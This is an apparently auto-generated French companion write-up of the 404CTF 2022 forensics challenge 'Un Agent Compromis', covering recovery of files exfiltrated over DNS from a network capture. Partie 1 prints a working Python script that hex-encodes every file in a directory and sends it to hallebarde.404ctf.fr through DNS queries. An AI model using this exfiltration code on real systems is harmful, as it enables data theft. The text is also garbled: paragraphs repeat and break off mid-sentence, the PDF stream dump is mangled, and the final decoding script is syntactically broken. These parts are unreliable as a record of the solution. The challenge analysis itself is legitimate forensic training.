# Un Agent Compromis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CEF815C2E5E9D1C1`
> Repository: apoirrier/CTFs-writeups
> Original path: 404CTF2022/Forensics/AgentCompromis.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Forensics/AgentCompromis.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** 404 CTF 2022
**Difficulty:** 

## Description

Nous avons surpris un de nos agents en train d'envoyer des fichiers confidentiels depuis son ordinateur dans nos locaux vers Hallebarde. Malheureusement, il a eu le temps de finir l'exfiltration et de supprimer les fichiers en question avant que nous l'arrêtions. Heureusement, nous surveillons ce qu'il se passe sur notre réseau et nous avons donc une capture réseau de l'activité de son ordinateur. Retrouvez le fichier qu'il a téléchargé pour exfiltrer nos fichiers confidentiels. On nous donne une capture réseau qu'on ouvre avec Wireshark. Je commence par analyser le type de traffic avec Statistiques -> Hiérarchie des protocoles. Parmi les paquets majoritaires, on a: les paquets TCP, mais la

## Concept

Reproduce the documented solution for Un Agent Compromis and recover the flag.

## Objective

Reproduce the documented solution for Un Agent Compromis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 3/4 snippets parsed; none executed.

## Indicators

- Partie 1
- Partie 2
- Partie 3
- Partie 3 (command 2)

## Tools

python, file, wireshark

## Phases

### analysis: Partie 1

Nous avons surpris un de nos agents en train d'envoyer des fichiers confidentiels depuis son ordinateur dans nos locaux vers Hallebarde. Malheureusement, il a eu le temps de finir l'exfiltration et de supprimer les fichiers en question avant que nous l'arrêtions. Heureusement, nous surveillons ce qu'il se passe sur notre réseau et nous avons donc une capture réseau de l'activité de son ordinateur. Retrouvez le fichier qu'il a téléchargé pour exfiltrer nos fichiers confidentiels. On nous donne un

```python
import binascii
import os
import dns.resolver
import time

def read_file(filename):
    with open(filename, "rb") as f:
        return binascii.hexlify(f.read())

def exfiltrate_file(filename):
    dns.resolver.resolve("never-gonna-give-you-up.hallebarde.404ctf.fr")
    time.sleep(0.1)
    dns.resolver.resolve(binascii.hexlify(filename.encode()).decode() + ".hallebarde.404ctf.fr")
    content = read_file(filename)
    time.sleep(0.1)
    dns.resolver.resolve("626567696E.hallebarde.404ctf.fr")
    time.sleep(0.1)
    for i in range(len(content)//32):
        hostname = content[i * 32: i * 32 + 32].decode()
        dns.resolver.resolve(hostname + ".hallebarde.404ctf.fr")
        time.sleep(0.1)
    if len(content) > (len(content)//32)*32:
        hostname = content[(len(content)//32)*32:].decode()
        dns.resolver.resolve(hostname + ".hallebarde.404ctf.fr")
        time.sleep(0.1)
    dns.resolver.resolve("656E64.hallebarde.404ctf.fr")
    time.sleep(60)

if __name__ == "__main__":
    files = os.listdir()
    print(files)
    for file in files:
        print(file)
        exfiltrate_file(file)

flag = """"""
```

### analysis: Partie 2

Maintenant, nous avons besoin de savoir quels fichiers il a exfiltré. Format du flag : <REDACTED_FLAG> Le nom des fichiers doit être mis par ordre alphabétique. Le code Python montre que l'attaquant utilise des requêtes DNS pour exfiltrer les fichiers: never-gonna-give-you-up.hallebarde.404ctf.fr indique le début de l'extraction d'un fichier; vient ensuite X.hallebarde.404ctf.fr où X est le nom du fichier encodé en hexadécimal; vient ensuite 626567696E.hallebarde.404ctf.fr

```python
from struct import pack
from scapy.all import *

files = {}
IDLE, WAIT_NAME, WAIT_DATA = 0,1,2
processing = IDLE
current_file = ""
for packet in rdpcap('capture-reseau.pcapng'):
    if "IP" not in packet or not packet.haslayer(DNSQR) or packet["IP"].src != "{target_ip}":
        continue
    name = packet[DNSQR].qname.decode()
    if ".hallebarde.404ctf.fr" not in name:
        continue
    if "656E64.hallebarde.404ctf.fr" in name:
        processing = IDLE
    if processing == WAIT_NAME:
        current_file = bytes.fromhex(name.split(".")[0]).decode()
        files[current_file] = b""
        processing = IDLE
    if processing == WAIT_DATA:
        files[current_file] += bytes.fromhex(name.split(".")[0])
    if "never-gonna-give-you-up.hallebarde.404ctf.fr" in name:
        processing = WAIT_NAME
    if "626567696E.hallebarde.404ctf.fr" in name:
        processing = WAIT_DATA

flag = "<REDACTED_FLAG>"
for filename in sorted(files):
    with open("exfiltrated/{}".format(filename), "wb") as f:
        f.write(files[filename])
    flag += (filename + ",")
flag = flag[:len(flag)-1] + "}"
print(flag)
```

### analysis: Partie 3

Il semblerait que l'agent compromis a effacé toutes les sauvegardes des fichiers qu'il a exfiltré. Récupérez le contenu des fichiers. Le réseau était un peu instable lors de la capture, des trames ont pu être perdues. On a donc 4 fichiers à regarder. exfiltration.py est le même que celui qu'on connaît déjà, flag.txt est un faux flag, hallebarde.png est complet à part une petite bande de données mais a priori rien de corrompu. En revanche le PDF ne s'ouvre pas, il manque probablement des bytes qu

```python
import re
import zlib

with open("exfiltrated/super-secret.pdf", "rb") as f:
    data = f.read()

stream = re.compile(b'.*?FlateDecode.*?stream(.*?)endstream', re.S)

for s in re.findall(stream,data):
    print("OBJ")
    s = s.strip(b'\r\n')
    try:
        print(zlib.decompress(s).decode('UTF-8'))
        print("")
    except:
        pass
```

### analysis: Partie 3 (command 2)

Il semblerait que l'agent compromis a effacé toutes les sauvegardes des fichiers qu'il a exfiltré. Récupérez le contenu des fichiers. Le réseau était un peu instable lors de la capture, des trames ont pu être perdues. On a donc 4 fichiers à regarder. exfiltration.py est le même que celui qu'on connaît déjà, flag.txt est un faux flag, hallebarde.png est complet à part une petite bande de données mais a priori rien de corrompu. En revanche le PDF ne s'ouvre pas, il manque probablement des bytes qu

Documented artifact:
OBJ
0.1 w
q 0 0.028 595.275 841.861 re
W* n
q 0 0 0 rg
BT
56.8 773.989 Td /F1 12 Tf[2-1-35-2-122-7212-5111]TJ
ET
Q
Q

OBJ
OBJ
/CIDInit/ProcSet findresource begin
12 dict begin
begincmap
/CIDSystemInfo> def
/CMapName/Adobe-Identity-UCS def
/CMapType 2 def
1 begincodespacerange
 
endcodespacerange
24 beginbfchar
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
 
endbfchar
endcmap
CMapName currentdict /CMap defineresource pop
end
end

### analysis: Partie 3 (command 3)

Il semblerait que l'agent compromis a effacé toutes les sauvegardes des fichiers qu'il a exfiltré. Récupérez le contenu des fichiers. Le réseau était un peu instable lors de la capture, des trames ont pu être perdues. On a donc 4 fichiers à regarder. exfiltration.py est le même que celui qu'on connaît déjà, flag.txt est un faux flag, hallebarde.png est complet à part une petite bande de données mais a priori rien de corrompu. En revanche le PDF ne s'ouvre pas, il manque probablement des bytes qu

```python
cmap = {
    "01": "34",
    "02": "30",
    "03": "43",
    "04": "54",
    "05": "46",
    "06": "7B",
    "07": "44",
    "08": "4E",
    "09": "53",
    "0A": "5F",
    "0B": "33",
    "0C": "78",
    "0D": "66",
    "0E": "31",
    "0F": "6C",
    "10": "74",
    "11": "72",
    "12": "6E",
    "13": "68",
    "14": "61",
    "15": "65",
    "16": "62",
    "17": "64",
    "18": "7D",
}

def replace(s):
    ret = ""
    for i in range(0,len(s),2):
        ret += cmap[s[i:i+2]]
    return bytes.fromhex(ret)

s = "2-1-35-2-122-7212-5111"
ret = b""
while len(s) > 0:
    if s[0] == '')
        ret += replace(s[1:limit])
        s = s[limit+1:]
    else:
        s = s[1:]
print(ret)
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `404CTF2022/Forensics/AgentCompromis.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/404CTF2022/Forensics/AgentCompromis.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
